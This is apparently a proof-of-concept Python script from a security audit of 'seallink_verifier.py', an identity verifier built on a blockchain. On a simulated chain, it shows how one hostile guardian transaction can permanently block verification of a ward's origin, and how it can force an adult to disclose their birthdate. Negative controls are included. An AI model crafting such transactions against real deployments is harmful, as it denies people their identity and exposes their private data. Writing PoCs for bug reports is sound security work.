#!/usr/bin/env python3
"""PoC for S3-NEW1 [HIGH / BLOCKER — Brand-New Class I Code-Level Exploit]:
Hostile Guardian Permanent 0x0c-Unrecoverable Origin Bricking (Exploit A) AND
Permanent Sticky Adult State-4 Privacy Break (Exploit B) via ONE State-3 0x10
hitting `_check_0x10_at_h` L8134 in tools/seallink_verifier.py!

Root cause (tools/seallink_verifier.py L8102-8135):
    if not already_s4:
        if majority_opening_missing or (unknown_pre_trigger_p2wsh and not is_path2_elig_10):
            return "INCOMPLETE"

Exploit A — Permanent 0x0c-Unrecoverable Origin Bricking (HIGH / BLOCKER):
  1. Pre-trigger B_1 holds an unspent P2WSH (`unknown_unspent_spk` -> `unknown_pre_trigger_p2wsh = True`),
     rescued pre-trigger by childhood 0x0c B_2 (seq=2, clean P2WPKH P_g2).
  2. Calendar majority T arrives (NO capacity/1 at all — Path-1 is MATHEMATICALLY IMPOSSIBLE!).
  3. disposer + arbiter open Path-2 0x0c emancipation B_3 (seq=3, clean adult P_adult) at h_rec.
  4. Hostile guardian on B_2 broadcasts ONE State-3 0x10(B_3) at h_q in [h_rec, h_promo).
     State-3 lockout is supposed to IGNORE this 0x10! Instead, L8134 sees
     `unknown_pre_trigger_p2wsh=True and not is_path2_elig_10` -> returns "INCOMPLETE" ->
     verify_origin_and_status HALTS PERMANENTLY AT h_q WITH ORIGIN_STATUS_INCOMPLETE!
     Even a later clean disposer+arbiter 0x0c B_4 at H' > h_promo NEVER RUNS because
     the automaton always halts at h_q first — permanently bricking the ward's origin_id!
  Negative control A: Without that single State-3 0x10 on B_2, Path-2 B_3 cleanly ADMITS!

Exploit B — Permanent Sticky Adult State-4 Privacy Break (D19-DEC-3C):
  1. Ward origin/1 has majority_commitment + capacity/1 at h_cap.
  2. During State 3 ([h_cap, h_promo)), hostile guardian on B_1 emits ONE 0x10(B_rec) at h_q >= h_cap.
     Because locked_by_cap == True and active_seq == 1 (Path-2 majority already_s4 is impossible),
     State-3 lockout is 100% determined WITHOUT ever knowing majority_unix T!
  3. After Path-2 0x0c emancipates B_rec, adult omits opened_majority_unix per D19-DEC-3C.
  4. L8134 unconditionally returns "INCOMPLETE" (ORIGIN_STATUS_INCOMPLETE), permanently forcing
     the adult to disclose birthdate majority_unix for life!
  Negative control B: Without that single State-3 0x10 on B_1, omitting opened_majority_unix ADMITS!

Impl citations:
  - tools/seallink_verifier.py L8102-8135 (_check_0x10_at_h)
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = "300602010102010101"


def kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s3new1:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def h32(label: str) -> str:
    return sl.sha256(f"poc-s3new1:{label}".encode("utf-8")).hex()


def bh(h: int) -> str:
    return h32(f"blk-{h}")


def make_chain(tip_h: int = 750500, now: int = 1770000000) -> dict[str, Any]:
    blks = {bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fk = kp("funder")
    ftx = h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": bh(tip_h)},
            "end": {"height": tip_h, "hash": bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": ftx,
        "_fund_k": fk,
    }


def w_in(ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, key_info: dict[str, Any] | None = None) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])


def add_tx(ch: dict[str, Any], txid: str, h: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, opreturn_hex: str | None = None) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [w_in(ch)],
        "outputs": outs,
    }


def add_name(ch: dict[str, Any], name: str, reg: dict[str, Any], owner_pol: dict[str, Any], val_obj: dict[str, Any], *, first_h: int, upd_h: int, extra_updates: list[dict[str, Any]] | None = None) -> dict[str, Any]:
    rec = sv.make_name_history(name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h, extra_updates=extra_updates)
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    assert sv.jsonschema_available() is True, "strict Draft 2020-12 jsonschema must be enabled"
    ch = make_chain(tip_h=750500)
    ki_o, ki_cred = kp("iss-o"), kp("iss-cred")
    pg1, pg2, padult, padult4 = kp("pg1"), kp("pg2"), kp("adult"), kp("adult4")
    kd, ka, kc, kg1_o, kg1_gr, k_bs, k_ss, k_ss2 = (
        kp("disp"), kp("arb"), kp("chal"), kp("g1-o"), kp("g1-gr"), kp("bseal"), kp("sseal"), kp("sseal2")
    )

    iss_reg = {"txid": h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {"name": "id/reg", "owner_policy": ki_o["owner_pol"], "registration": iss_reg, "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]}}
    add_name(ch, "id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}}, first_h=748000, upd_h=748100)

    g1_reg = {"txid": h32("g1-fu"), "vout": 0}
    g1_pin = {"name": "id/g1", "owner_policy": kg1_o["owner_pol"], "registration": g1_reg}
    add_name(ch, "id/g1", g1_reg, kg1_o["owner_pol"], {"link": {"grant": kg1_gr["xonly"]}}, first_h=748000, upd_h=748100)

    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk_b, vac_ws = sl.compile_script_policy(vac_pol)
    assert vac_ws is not None
    vac_spk = vac_spk_b.hex()

    bseal_tx, sseal_tx, ros_tx, vac_tx, rseal_tx = h32("bseal"), h32("sseal"), h32("ros"), h32("vac"), h32("rseal")
    add_tx(ch, bseal_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch, sseal_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
    add_tx(ch, ros_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    add_tx(ch, vac_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})
    add_tx(ch, rseal_tx, 748200, {"0": {"script_pubkey_hex": vac_spk, "value_sat": 1000}})

    maj_t = ch["block_times"]["749200"]
    maj_salt = h32("maj-salt")
    q_one = {"den": 1, "min": 1, "num": 1}
    orig_p = {
        "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
        "claims": {
            "intended_name": "id/ward",
            "intended_owner_policy": pg1["owner_pol"],
            "majority_commitment": sl.clause_commit(maj_salt, {"majority_unix": maj_t}),
        },
        "genesis": GENESIS,
        "guardian_policy": {
            "appointment_delay_blocks": 144, "arbiter_pk": ka["pk33"], "challenger_pk": kc["pk33"], "disposer_pk": kd["pk33"],
            "quorums": {"contract_assent": q_one, "custody_change": q_one, "effect_grant": q_one, "routine_read": q_one},
            "revision": 1, "revision_size": 1,
            "roster_seal": {"script_policy": vac_pol, "txid": ros_tx, "vout": 0},
            "slots": [{"initial_guardian_commitment": sl.clause_commit(h32("g1-s"), g1_pin), "slot": 1, "vacant_utxo": {"txid": vac_tx, "vout": 0}}],
        },
        "issuer": iss_role_pin,
        "name_recovery": {
            "arbiter_pk": ka["pk33"], "delay_blocks": 144, "disposer_pk": kd["pk33"],
            "mode": "dual_party_delayed", "recovery_seal": {"script_policy": vac_pol, "txid": rseal_tx, "vout": 0},
        },
        "network": "main", "origin_class": "person", "request_sha256": h32("req-w"),
        "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
        "subject_initial_key": pg1["xonly"], "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_cred["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = h32("orig-atx")
    add_tx(ch, orig_atx, 748300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    w_reg = {"txid": h32("w-fu"), "vout": 0}
    b1_obj = {
        "binding_mode": "initial", "genesis": GENESIS, "name": "id/ward", "network": "main",
        "origin_id": oid, "owner_policy": pg1["owner_pol"], "registration": w_reg, "seq": 1,
        "type": "seallink-name-binding/1",
    }
    b1_id = sl.object_id(b1_obj)
    bind_tx = h32("w-bind")
    ch["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = bind_tx
    add_tx(ch, bind_tx, 748500, {}, inputs=[w_in(ch, bseal_tx, 0, key_info=k_bs)], opreturn_hex=sl.encode_opreturn(0x0c, b1_id, reg_txid_hex=w_reg["txid"], reg_vout=0).hex())

    v = sv.Tier1Verifier(trusted_origin_issuer_pins=[iss_pin], enabled_modules=sv.ALL_OPTIONAL_MODULES)

    # ==================================================================
    # EXPLOIT A [Class I BLOCKER/HIGH]:
    # Pre-trigger B_1 transferred to unspent P2WSH -> unknown_pre_trigger_p2wsh = True.
    # Childhood 0x0c B_2 (seq=2, clean P2WPKH pg2) rescues pre-trigger (promotes at 748844 < T at 749200).
    # Majority T arrives at 749200 (NO capacity/1 -> Path-1 mathematically impossible!).
    # disposer + arbiter open Path-2 0x0c B_3 (seq=3, clean padult) at h_rec=749220 -> h_promo=749364.
    # Hostile guardian on B_2 broadcasts ONE State-3 0x10(B_3) at h_q=749230!
    # -> L8134 HALTS PERMANENTLY WITH ORIGIN_STATUS_INCOMPLETE (even blocking a later 0x0c B_4)!
    # ==================================================================
    ch_a = copy.deepcopy(ch)
    b1_rec = add_name(ch_a, "id/ward", w_reg, pg1["owner_pol"], {"link": {"origin": oid}}, first_h=748400, upd_h=748600)
    unk_p2wsh_spk = b"\x00\x20" + sl.sha256(b"opaque-p2wsh-script")
    prev_b1 = b1_rec["updates"][-1]
    b1_rec["updates"].append({
        "op": "NAME_UPDATE", "txid": h32("b1-to-unk-p2wsh"), "vout": 0,
        "confirmed_height": 748650, "block_hash": bh(748650), "block_time": ch_a["block_times"]["748650"],
        "owner_policy": {"kind": "unknown_unspent_spk", "spk_hex": unk_p2wsh_spk.hex()},
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", unk_p2wsh_spk, name=b"id/ward", value=b"{}").hex(),
        "prev_input": {"txid": prev_b1["txid"], "vout": 0, "witness_policy": pg1["owner_pol"], "sighash_bytes": [0x01]},
    })

    b2_reg = {"txid": h32("b2-child-fu"), "vout": 0}
    b2_obj = {
        "binding_mode": "recovery", "genesis": GENESIS, "name": "id/ward-b2", "network": "main",
        "next_recovery_policy": vac_pol, "next_recovery_vout": 1, "origin_id": oid,
        "owner_policy": pg2["owner_pol"], "registration": b2_reg, "seq": 2, "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    b2_id = sl.object_id(b2_obj)
    rec1_tx = h32("rec1-child")
    ch_a["txs"][rseal_tx]["outputs"]["0"]["spent_by_txid"] = rec1_tx
    add_tx(ch_a, rec1_tx, 748700, {"1": {"script_pubkey_hex": vac_spk, "value_sat": 1000}}, inputs=[{"prev_txid": rseal_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}], opreturn_hex=sl.encode_opreturn(0x0c, b2_id, reg_txid_hex=b2_reg["txid"], reg_vout=0).hex())

    b3_reg = {"txid": h32("b3-emanc-fu"), "vout": 0}
    add_name(ch_a, "id/ward-emanc", b3_reg, padult["owner_pol"], {"link": {"origin": oid}}, first_h=749210, upd_h=749250)
    b3_obj = {
        "binding_mode": "recovery", "genesis": GENESIS, "name": "id/ward-emanc", "network": "main",
        "next_recovery_policy": vac_pol, "next_recovery_vout": 1, "origin_id": oid,
        "owner_policy": padult["owner_pol"], "registration": b3_reg, "seq": 3, "supersedes_binding_id": b2_id,
        "type": "seallink-name-binding/1",
    }
    b3_id = sl.object_id(b3_obj)
    rec2_tx = h32("rec2-emanc")
    ch_a["txs"][rec1_tx]["outputs"]["1"]["spent_by_txid"] = rec2_tx
    add_tx(ch_a, rec2_tx, 749220, {"1": {"script_pubkey_hex": vac_spk, "value_sat": 1000}}, inputs=[{"prev_txid": rec1_tx, "prev_vout": 1, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}], opreturn_hex=sl.encode_opreturn(0x0c, b3_id, reg_txid_hex=b3_reg["txid"], reg_vout=0).hex())

    # Even add a subsequent clean 0x0c B_4 after h_promo (at h=749500) to prove permanent bricking!
    b4_reg = {"txid": h32("b4-rescue-fu"), "vout": 0}
    add_name(ch_a, "id/ward-rescue4", b4_reg, padult4["owner_pol"], {"link": {"origin": oid}}, first_h=749480, upd_h=749510)
    b4_obj = {
        "binding_mode": "recovery", "genesis": GENESIS, "name": "id/ward-rescue4", "network": "main",
        "next_recovery_policy": vac_pol, "next_recovery_vout": 1, "origin_id": oid,
        "owner_policy": padult4["owner_pol"], "registration": b4_reg, "seq": 4, "supersedes_binding_id": b3_id,
        "type": "seallink-name-binding/1",
    }
    rec3_tx = h32("rec3-rescue4")
    ch_a["txs"][rec2_tx]["outputs"]["1"]["spent_by_txid"] = rec3_tx
    add_tx(ch_a, rec3_tx, 749500, {"1": {"script_pubkey_hex": vac_spk, "value_sat": 1000}}, inputs=[{"prev_txid": rec2_tx, "prev_vout": 1, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}], opreturn_hex=sl.encode_opreturn(0x0c, sl.object_id(b4_obj), reg_txid_hex=b4_reg["txid"], reg_vout=0).hex())

    # Hostile guardian on B_2 emits ONE State-3 0x10(B_3) at h_q = 749230 (block_time >= T!)
    add_name(ch_a, "id/ward-b2", b2_reg, pg2["owner_pol"], {"link": {"origin": oid}}, first_h=748680, upd_h=748900, extra_updates=[
        {"txid": h32("b2-state3-0x10"), "confirmed_height": 749230, "value": {}, "opreturn_hex": sl.encode_opreturn(0x10, b3_id).hex()},
    ])
    ob_a = {
        "majority_salt_hex": maj_salt, "name_binding": b1_obj, "name_binding_txid": bind_tx,
        "opened_majority_unix": maj_t, "origin": orig_env, "origin_anchor_txid": orig_atx,
        "recovery_bindings": [b2_obj, b3_obj, b4_obj],
    }
    st_a_exp, err_a_exp = v.verify_origin_and_status(ob_a, clean_ch(ch_a))
    assert st_a_exp is None and err_a_exp == "ORIGIN_STATUS_INCOMPLETE", (st_a_exp, err_a_exp)

    # Negative control A: Without that single State-3 0x10 on B_2, emancipation ADMITS cleanly!
    ch_a_ctrl = copy.deepcopy(ch_a)
    ch_a_ctrl["names"]["id/ward-b2"]["updates"].pop()  # remove the single State-3 0x10
    st_a_ctrl, err_a_ctrl = v.verify_origin_and_status(ob_a, clean_ch(ch_a_ctrl))
    assert err_a_ctrl is None and st_a_ctrl is not None and st_a_ctrl["capacity"] == "autonomous", (st_a_ctrl, err_a_ctrl)
    print(f"PASS [Class-I S3-NEW1 Exploit-A]: ONE State-3 0x10 on B_2 (with pre-trigger unspent P2WSH on B_1, NO capacity/1) PERMANENTLY BRICKS origin (even past B_4!) -> {err_a_exp} (control without 0x10 -> ADMIT)")

    # ==================================================================
    # EXPLOIT B [Class I — Permanent Sticky Adult State-4 Privacy Break]:
    # capacity/1 confirms at h_cap=749010. During State 3 ([749010, 749194)), hostile guardian
    # on B_1 emits ONE 0x10(B_rec) at h_q=749060 >= h_cap.
    # Path-2 0x0c emancipates B_rec at 749194. Adult omits opened_majority_unix per D19-DEC-3C!
    # -> L8134 returns ORIGIN_STATUS_INCOMPLETE even though locked_by_cap==True & active_seq==1!
    # ==================================================================
    ch_b = copy.deepcopy(ch)
    cap_p = {
        "basis_sha256": h32("cap-b"), "genesis": GENESIS, "issued_at": ch_b["block_times"]["749010"],
        "issuer": iss_role_pin, "network": "main", "next_status_policy": k_ss2["owner_pol"],
        "next_status_vout": 1, "origin_id": oid, "status_prev_outpoint": {"txid": sseal_tx, "vout": 0},
        "subject_new_owner_policy": padult["owner_pol"], "type": "seallink-capacity/1",
    }
    cap_env = sl.sign_envelope(cap_p, [ki_cred["sk"]])
    cap_tx = h32("cap-tx-b")
    ch_b["txs"][sseal_tx]["outputs"]["0"]["spent_by_txid"] = cap_tx
    add_tx(ch_b, cap_tx, 749010, {"1": {"script_pubkey_hex": k_ss2["p2wpkh_spk"], "value_sat": 1000}}, inputs=[w_in(ch_b, sseal_tx, 0, key_info=k_ss)], opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(cap_env)).hex())

    brec_b_reg = {"txid": h32("brec-b-fu"), "vout": 0}
    add_name(ch_b, "id/adult-b", brec_b_reg, padult["owner_pol"], {"link": {"origin": oid}}, first_h=749020, upd_h=749080)
    brec_b_obj = {
        "binding_mode": "recovery", "genesis": GENESIS, "name": "id/adult-b", "network": "main",
        "next_recovery_policy": vac_pol, "next_recovery_vout": 1, "origin_id": oid,
        "owner_policy": padult["owner_pol"], "registration": brec_b_reg, "seq": 2, "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    brec_b_id = sl.object_id(brec_b_obj)
    rec_b_tx = h32("rec-b-tx")
    ch_b["txs"][rseal_tx]["outputs"]["0"]["spent_by_txid"] = rec_b_tx
    add_tx(ch_b, rec_b_tx, 749050, {"1": {"script_pubkey_hex": vac_spk, "value_sat": 1000}}, inputs=[{"prev_txid": rseal_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}], opreturn_hex=sl.encode_opreturn(0x0c, brec_b_id, reg_txid_hex=brec_b_reg["txid"], reg_vout=0).hex())

    # Hostile guardian on B_1 emits ONE State-3 0x10(brec_b_id) at h_q=749060 >= h_cap=749010!
    add_name(ch_b, "id/ward", w_reg, pg1["owner_pol"], {"link": {"origin": oid}}, first_h=748400, upd_h=748600, extra_updates=[
        {"txid": h32("b1-state3-0x10-priv"), "confirmed_height": 749060, "value": {}, "opreturn_hex": sl.encode_opreturn(0x10, brec_b_id).hex()},
    ])
    # Adult omits opened_majority_unix & majority_salt_hex (Sticky Adult State-4 Privacy D19-DEC-3C!)
    ob_b_private = {
        "capacity_record": cap_env, "name_binding_txid": bind_tx, "origin": orig_env,
        "origin_anchor_txid": orig_atx, "recovery_bindings": [brec_b_obj],
    }
    st_b_exp, err_b_exp = v.verify_origin_and_status(ob_b_private, clean_ch(ch_b))
    assert st_b_exp is None and err_b_exp == "ORIGIN_STATUS_INCOMPLETE", (st_b_exp, err_b_exp)

    # Negative control B: Without that single State-3 0x10 on B_1, Sticky Adult State-4 Privacy ADMITS without opening majority_unix!
    ch_b_ctrl = copy.deepcopy(ch_b)
    ch_b_ctrl["names"]["id/ward"]["updates"].pop()
    st_b_ctrl, err_b_ctrl = v.verify_origin_and_status(ob_b_private, clean_ch(ch_b_ctrl))
    assert err_b_ctrl is None and st_b_ctrl is not None and st_b_ctrl["capacity"] == "autonomous", (st_b_ctrl, err_b_ctrl)
    print(f"PASS [Class-I S3-NEW1 Exploit-B]: ONE State-3 0x10 on B_1 (>= h_cap) permanently destroys Sticky Adult State-4 Privacy -> {err_b_exp} (control without 0x10 -> ADMIT)")


if __name__ == "__main__":
    main()
